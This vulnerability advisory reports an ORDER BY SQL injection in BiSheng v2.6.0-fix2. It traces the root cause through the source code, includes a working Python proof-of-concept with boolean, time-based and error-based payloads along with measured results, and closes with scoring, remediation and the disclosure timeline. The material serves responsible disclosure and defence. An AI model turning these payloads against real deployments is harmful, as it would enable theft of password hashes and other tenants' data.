# BiSheng v2.6.0-fix2 knowledge-space order_field SQL injection (CWE-89, CVSS 7.7)

## Summary

BiSheng v2.6.0-fix2 concatenates the order_field and order_sort query parameters into the ORDER BY clause of the knowledge-space children and search endpoints without validation or allowlisting. Any authenticated user who holds the view_space permission on a space can inject SQL expressions and use boolean, time-based, and error-based blind techniques to read arbitrary tables reachable by the application's database account, including user password hashes and other tenants' data. view_space is held by a space owner (creating a space requires a configured workbench embedding model) and, per the source, by any authenticated user on a released PUBLIC space. The injection is reachable over GET requests through both parameters and through two separate endpoints, and requires no user interaction beyond an authenticated session.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified on v2.6.0-fix2, the latest 2.6.x GitHub Release, commit 09b9b4d8, released 2026-08-11; earlier 2.x versions were not dynamically tested)
Component: knowledge-space listing API, GET /api/v1/knowledge/space/{space_id}/children and GET /api/v1/knowledge/space/{space_id}/search
CWE: CWE-89

ROOT CAUSE

Both endpoints take two free-form query parameters, order_field and order_sort, typed as plain str with no Literal, Enum, or pattern constraint:

    src/backend/bisheng/knowledge/api/endpoints/knowledge_space.py:273-306
      @router.get("/{space_id}/children")
      async def list_space_children(
          space_id: int,
          parent_id: int | None = None,
          ...
          order_field: str = "file_type",
          order_sort: str = "asc",
          ...
      ) -> Any:
          ...
          result = await svc.list_space_children(
              space_id,
              parent_id,
              file_ids,
              order_field,
              order_sort,
              file_status=file_status,
              cursor=cursor,
              page_size=page_size,
              file_type=file_type,
          )

    src/backend/bisheng/knowledge/api/endpoints/knowledge_space.py:309-333
      @router.get("/{space_id}/search")
      async def search_space_children(
          space_id: int,
          parent_id: int | None = None,
          page: int = 1,
          page_size: int = 20,
          order_field: str = "file_type",
          order_sort: str = "asc",
          ...
      ) -> Any:
          result = await svc.search_space_children(
              space_id,
              parent_id,
              ...
              order_field=order_field,
              order_sort=order_sort,
          )

The service passes both values straight to the DAO after the permission check:

    src/backend/bisheng/knowledge/domain/services/knowledge_space_service.py:2699-2704
        await self._require_read_permission(space_id)
        ...
            await self._require_permission_id("knowledge_space", space_id, "view_space")

    src/backend/bisheng/knowledge/domain/services/knowledge_space_service.py:2721-2732
        visible_page_items, has_more = await self._scan_visible_child_items(
            space_id=space_id,
            ...
            order_field=order_field,
            order_sort=order_sort,
            ...
        )

The DAO builds the ORDER BY fragment by string concatenation. Only the exact value "file_type" has a dedicated branch; every other value is emitted verbatim. order_sort is uppercased only:

    src/backend/bisheng/knowledge/domain/models/knowledge_space_file.py:246-286
      @staticmethod
      def order_field_text(order_field: str, order_sort: str) -> str:
          order_sort = order_sort.upper()
          order_text = ""
          if order_field == "file_type":
              ...
          else:
              order_text += f"{order_field} {order_sort}"
          if order_field != "update_time":
              order_text += ", update_time desc"
          return order_text

The returned string is wrapped in text() and passed to order_by() at two sinks in the same file:

    src/backend/bisheng/knowledge/domain/models/knowledge_space_file.py:234
              statement = statement.order_by(text(cls.order_field_text(order_field, order_sort)))

    src/backend/bisheng/knowledge/domain/models/knowledge_space_file.py:239
              statement = statement.order_by(text(cls.order_field_text(order_field, order_sort)))

When cursor is absent (the common first-page request), the offset branch at lines 236-239 runs and reaches the sink at line 239 for any non-empty order_field and order_sort. The /search endpoint reaches the same helper through a second DAO:

    src/backend/bisheng/knowledge/domain/models/knowledge_file.py:535-538
          if order_field and order_sort:
              from bisheng.knowledge.domain.models.knowledge_space_file import SpaceFileDao

              statement = statement.order_by(text(SpaceFileDao.order_field_text(order_field, order_sort)))

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "order_field is a fixed front-end dropdown value." It is a bare str query parameter. The server accepts if(1=1,id,file_name), if(1=1,sleep(1),id), and extractvalue(1,concat(0x7e,(select version()))); the first changes the returned row order, the second changes the response time, and the third returns a business error containing the MySQL version.
- "The view_space check neutralizes the injection." The permission check runs before the DAO and only decides whether the query is allowed to execute. It does not parse or constrain the ORDER BY expression, so an authorized user can inject through the same request. A user without view_space receives business status_code 18040 and zero rows, and the injected sleep request returns in 0.039 s, confirming the permission boundary is enforced before the DAO rather than by neutralizing the payload.
- "order_sort is safe because it is uppercased." UPPER() removes neither punctuation nor keywords. order_sort=asc,(select sleep(1)) measured 4.140 s on the file_type branch and 2.114 s on the id branch.
- "Only the attacker's own rows are reachable." The outer ORM query is limited to the caller's space, but the injected ORDER BY text is raw SQL evaluated by MySQL. A subquery in ORDER BY is not rewritten and receives no tenant filter. The application's database account can SELECT arbitrary tables; the shipped configuration connects as the database root account (docker/bisheng/config/config.yaml:4).
- "/search needs a keyword and an Elasticsearch hit, so it is not a second injection point." Without a keyword, /search goes directly to the SQL path; the boolean pair on /search changed the order exactly as on /children, and adding a tag filter did not change the result. With a keyword on an empty space, the Elasticsearch index can fail first; that is an environment limitation of that specific path, not an access control.
- "The 18040 response proves the data is protected even for the owner." The 18040 response only applies to users without view_space. The space owner holds view_space and reaches the vulnerable query, which is the tested precondition. Per the source, an authenticated user also receives view_space on any space that is type SPACE, released, and PUBLIC, through _public_space_viewer_permission_ids (knowledge_space_service.py:1240-1263); that path is source-verified, not dynamically tested.
- "This needs no configuration, so it is not a real precondition." The owner path requires a configured workbench embedding model: create_knowledge_space() calls LLMService.get_workbench_llm() and raises WorkbenchEmbeddingError (10810) when the embedding model is unset (knowledge_space_service.py:1444-1446). Our test deployment had only knowledge_llm, and a temporary linsight_llm fixture was inserted solely to create the test space (removed after the run). The public-space path requires the space to be released and PUBLIC. These are setup requirements for holding view_space; once it is held, the payload reaches the DAO unchanged.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng v2.6.0-fix2 deployment (commit 09b9b4d8).
  - An authenticated account that has view_space on a knowledge space. The account must own the space or have been granted view_space. Self-registration is enabled by default (src/backend/bisheng/initdb_config.yaml:72, enable_registration: true), but creating a space also requires a configured workbench embedding model: create_knowledge_space() calls LLMService.get_workbench_llm() and raises WorkbenchEmbeddingError (10810) when no embedding model is set (knowledge_space_service.py:1444-1446). The supplied script only lists an existing space, so this dependency applies to the one-time space setup, not to a PoC run. Per the source, an authenticated user also holds view_space on a released PUBLIC space (_public_space_viewer_permission_ids, knowledge_space_service.py:1240-1263); that path was not dynamically tested. Anonymous requests receive HTTP 401.
  - The target space must contain exactly two children whose id order is the reverse of their filename order (for example, create a folder named "zzz" first and one named "aaa" second, or upload two files in that order).
  - The PoC itself requires no embedding model or file parser: it only lists an already-existing space, so it does not trigger KB creation or parsing.
  - The PoC is read-only. Every request is a GET; it writes nothing and does not modify any record. The session cookie is supplied by the operator through an environment variable; no credential is embedded in the script.

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    export BISHENG_SPACE_ID=<id of a space you can read, with two children>
    export BISHENG_COOKIE='<your own authenticated session cookie>'
    (Windows cmd: set BISHENG_BASE=http://127.0.0.1:7860 and so on; PowerShell: $env:BISHENG_BASE="http://127.0.0.1:7860", etc. BISHENG_BASE defaults to http://127.0.0.1:7860 and can be omitted locally.)

Save the following as poc_bisheng_order_field_sqli.py, then run:
    python3 poc_bisheng_order_field_sqli.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 knowledge-space order_field SQL injection (CWE-89, CVSS 7.7)
# Dynamically verified 2026-11-22 against BiSheng v2.6.0-fix2.

import json
import os
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
COOKIE = os.environ.get("BISHENG_COOKIE", "").strip()
SPACE_ID = os.environ.get("BISHENG_SPACE_ID", "").strip()
TAG = os.environ.get("BISHENG_TAG", "poc")
MARKER = "BISHENG_MARKER_" + TAG

if not COOKIE or not SPACE_ID:
    print("Set BISHENG_COOKIE to your own authenticated session cookie")
    print("and BISHENG_SPACE_ID to a space you can read (exactly two children).")
    sys.exit(2)

CHILDREN = "/api/v1/knowledge/space/" + urllib.parse.quote(SPACE_ID, safe="") + "/children"
SEARCH = "/api/v1/knowledge/space/" + urllib.parse.quote(SPACE_ID, safe="") + "/search"


def get(path, params, timeout=120):
    url = BASE + path + "?" + urllib.parse.urlencode(params, doseq=True)
    req = urllib.request.Request(url)
    req.add_header("Cookie", COOKIE)
    started = time.perf_counter()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            status = resp.status
            raw = resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        status = exc.code
        raw = exc.read().decode("utf-8", "replace")
    except urllib.error.URLError as exc:
        status = -1
        raw = repr(exc)
    elapsed = time.perf_counter() - started
    try:
        body = json.loads(raw)
    except ValueError:
        body = {}
    return status, body, elapsed, raw


def names(body):
    data = body.get("data") if isinstance(body, dict) else None
    if isinstance(data, dict):
        items = data.get("data") or []
    elif isinstance(data, list):
        items = data
    else:
        items = []
    return [item.get("file_name") for item in items if isinstance(item, dict)]


def report(label, status, body, elapsed):
    code = body.get("status_code") if isinstance(body, dict) else None
    print("[*] %s: HTTP %s body_status %s %.3fs" % (label, status, code, elapsed))


base = {"order_sort": "asc", "page_size": "2"}

status, body, elapsed, raw = get(CHILDREN, dict(base, order_field="id"))
report("N0 baseline id", status, body, elapsed)
id_order = names(body)
print("    " + repr(id_order))

status, body, elapsed, raw = get(CHILDREN, dict(base, order_field="if(1=1,id,file_name)"))
report("B1 boolean true", status, body, elapsed)
true_order = names(body)
print("    " + repr(true_order))

status, body, elapsed, raw = get(CHILDREN, dict(base, order_field="if(1=2,id,file_name)"))
report("B2 boolean false", status, body, elapsed)
false_order = names(body)
print("    " + repr(false_order))
print("    boolean payload changed the ORDER BY: %s" % (true_order != false_order))
print("    true equals id order: %s; false equals filename order: %s"
      % (true_order == id_order, false_order == sorted(id_order)))

status, body, elapsed, raw = get(CHILDREN, dict(base, order_field="if(1=1,sleep(1),id)"))
report("T1 time-based true", status, body, elapsed)

status, body, elapsed, raw = get(CHILDREN, dict(base, order_field="if(1=2,sleep(1),id)"))
report("T2 time-based false control", status, body, elapsed)

status, body, elapsed, raw = get(
    CHILDREN, {"order_field": "id", "order_sort": "asc,(select sleep(1))", "page_size": "2"}
)
report("S1 order_sort injection", status, body, elapsed)

status, body, elapsed, raw = get(
    CHILDREN, dict(base, order_field="extractvalue(1,concat(0x7e,(select version())))")
)
report("E1 error-based", status, body, elapsed)
print("    DB error text present: %s" % ("XPATH syntax error" in raw))
print("    error snippet: " + raw[:300].replace("\n", " "))

status, body, elapsed, raw = get(
    SEARCH, {"order_field": "if(1=1,id,file_name)", "order_sort": "asc", "page": "1", "page_size": "20"}
)
report("X1 search boolean true", status, body, elapsed)
search_true = names(body)

status, body, elapsed, raw = get(
    SEARCH, {"order_field": "if(1=2,id,file_name)", "order_sort": "asc", "page": "1", "page_size": "20"}
)
report("X2 search boolean false", status, body, elapsed)
search_false = names(body)
print("    second endpoint (/search) order differs: %s" % (search_true != search_false))

print("[*] marker: " + MARKER)
print("[*] read-only run complete; delete any test folders or space you created.")
```

Reference results from the 2026-11-22 verification runs. Numbers are from the accompanying verification probe (the 2026-11-22 verification results) or the independent adversarial rerun, as labelled; a rerun of the pasted script on similar hardware produces comparable values.

Requests issued by the pasted script (one call each):
  - N0 baseline id returns the children in id order [zzz_first, aaa_second] in 0.067 s.
  - B1 if(1=1,id,file_name) returns [zzz_first, aaa_second] (id order).
  - B2 if(1=2,id,file_name) returns [aaa_second, zzz_first] (filename order). B1 equals the id order, B2 equals the filename order, so the HTTP query parameter changed the ORDER BY expression semantics.
  - T1 if(1=1,sleep(1),id) takes 2.084 s (two rows, one second each) versus the 0.067 s baseline.
  - T2 if(1=2,sleep(1),id) (false branch control) returns in well under a second, proving the delay is conditional and not network jitter.
  - S1 order_sort=asc,(select sleep(1)) with order_field=id takes 2.114 s. order_sort is an independent injection point.
  - E1 returns HTTP 200 with body status_code 500 and the text (pymysql.err.OperationalError) (1105, "XPATH syntax error: '~8.0.46'"), followed by the complete failing SQL statement, leaking the MySQL version and the query text.
  - X1/X2 on /search without a keyword produce the same boolean order flip ([zzz_first, aaa_second] versus [aaa_second, zzz_first]); /search is a second entry point.

Additional probes in the same verification campaign (not issued by the pasted script):
  - N0 baseline id measured three times in the probe: 0.067 / 0.072 / 0.052 s (median 0.067 s).
  - N1 order_field=file_type control returns [aaa_second, zzz_first] in 0.051 s.
  - T1 measured a second time in the probe: 2.085 s.
  - T1b if(id>0,sleep(1),0) takes 2.097 s and 2.091 s, proving per-row evaluation.
  - S1 with order_field=file_type (legal multi-key branch) takes 4.140 s; the same order_sort payload on order_field=id takes 2.114 s.
  - A tag-filtered /search boolean pair reproduces the same order flip.
  - Permission controls: a different authenticated user without view_space receives HTTP 200 with business status_code 18040 and zero rows, and an anonymous request receives HTTP 401. In the independent rerun, the denied user's injected sleep request (order_field=if(1=1,sleep(1),id)) returned in 0.039 s.
  - Independent adversarial rerun on 2026-11-22 against an independent space (space 52, users 45/46): baseline 0.031-0.047 s; T1 1.997 / 2.025 s; false-branch control 0.055 / 0.050 / 0.049 s; T1b 2.031 / 2.035 s; S1 (file_type) 4.072 / 4.092 s; S1 (id) 2.067 / 2.063 s; the error-based payload returned 500 on both /children and /search; the tag-filtered /search boolean pair reproduced.

## Impact

Vulnerability class: SQL injection (CWE-89) through an ORDER BY clause built by string concatenation in the knowledge-space listing endpoints.

Who is affected: deployments running v2.6.0-fix2 (verified). Earlier 2.x versions were not dynamically tested and are not claimed affected; operators on other 2.x builds should compare the cited code before assuming impact. v2.6.0-fix3 (non-Release) and v3.0.2 (the latest release known at the time of this report) were not tested. Exploitation requires an authenticated account with view_space on at least one knowledge space. Self-registration is enabled on the shipped configuration (src/backend/bisheng/initdb_config.yaml:72, enable_registration: true), and a user who creates a space becomes its owner, but space creation requires a configured workbench embedding model: create_knowledge_space() raises WorkbenchEmbeddingError when none is set (knowledge_space_service.py:1444-1446). Per the source (not dynamically tested), any authenticated user also holds view_space on a released PUBLIC space (_public_space_viewer_permission_ids, knowledge_space_service.py:1240-1263). Anonymous requests receive HTTP 401; a user without view_space receives business status_code 18040.

Attacker capabilities:
  - Determine the truth of arbitrary SQL predicates through the returned row order (boolean oracle).
  - Measure server-side delays through conditional sleep expressions (time oracle), including row-correlated conditions that prove per-row evaluation.
  - Force a 500 response that echoes the MySQL version and the complete failing SQL statement (error oracle).
  - Read arbitrary tables through subqueries, limited only by the privileges of the application's database account. The shipped configuration connects as the database root account (docker/bisheng/config/config.yaml:4), so the reachable data includes the user table (password hashes) and rows belonging to other tenants.
  - The injection is read-only: ORDER BY does not support stacked statements and the driver does not enable multi-statement queries, so the primary impact is confidentiality.

CVSS 3.1: 7.7 (High) - CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N
  AV:N  the endpoints are HTTP APIs reachable over the network
  AC:L  no special condition is required; the attacker's own space id is returned by the normal API and the payloads are simple expressions
  PR:L  an authenticated account with view_space is required (self-registration is enabled by default; a space owner holds view_space, and space creation needs a configured workbench embedding model)
  UI:N  no other user interaction is required
  S:C   the vulnerable component is the knowledge-space API; the impacted component is the MySQL DBMS that holds all tenants' data, a different security scope
  C:H   arbitrary database rows can be read, including user password hashes and other tenants' data
  I:N   the injection provides no write primitive
  A:N   the attack does not affect service availability

Alternative scoring:
  - If the API and the DBMS are treated as a single security scope, S:U gives CVSS 3.1 6.5 (Medium) (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N).
  - If locating a target space is treated as a high-complexity step, AC:H gives CVSS 3.1 6.3 (Medium) with S:C (CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:C/C:H/I:N/A:N); the attacker's own space id is provided by the normal API, so AC:L is the primary.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified as of 2026-11-23; v2.6.0-fix3 and v3.0.2 (the latest release known at the time of this report) were not tested for this issue; later 3.x releases were not tested either. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `High` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N` |
| **Score** | `7.7` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 0.560000; Impact (S:C) = 7.52 x (ISS - 0.029) - 3.25 x (ISS - 0.02)^15 = 3.992805; Exploitability = 8.22 x 0.85 x 0.77 x 0.68 x 0.85 = 3.109634; Base = roundup(min(1.08 x (3.992805 + 3.109634), 10)) = 7.7.

## Remediation

1. Replace the string concatenation with an allowlist: map order_field to a fixed SQLAlchemy column or pre-built expression, and map order_sort to ASC or DESC only; reject everything else with a 400.
2. Validate both parameters at the FastAPI boundary with Literal/Enum so unlisted values cannot reach the DAO.
3. Build the file_type multi-key ordering from constants, as the existing file_type branch already does, and keep it as the only special case.
4. Never pass text() built from request data to order_by(); use column objects or a fully parameterized expression.
5. Run the API's database account with least privilege (SELECT on the required tables only) to limit the impact of any future injection in this path.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-89 | Improper Neutralization of Special Elements used in an SQL Command | Primary weakness: the root cause described in Details. |
| 2 | CWE-943 | Improper Neutralization of Special Elements in Data Query Logic | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-22 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-27 | Reported privately to the vendor (GitHub Security Advisory GHSA-pw4v-rvhp-fw3r) |
| 2026-12-12 | This advisory prepared for publication (vendor's 10-business-day response window expired 2026-12-11 with no response) |
| TODO | Reported to the vendor (public GitHub issue [#NNN](<issue URL>)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
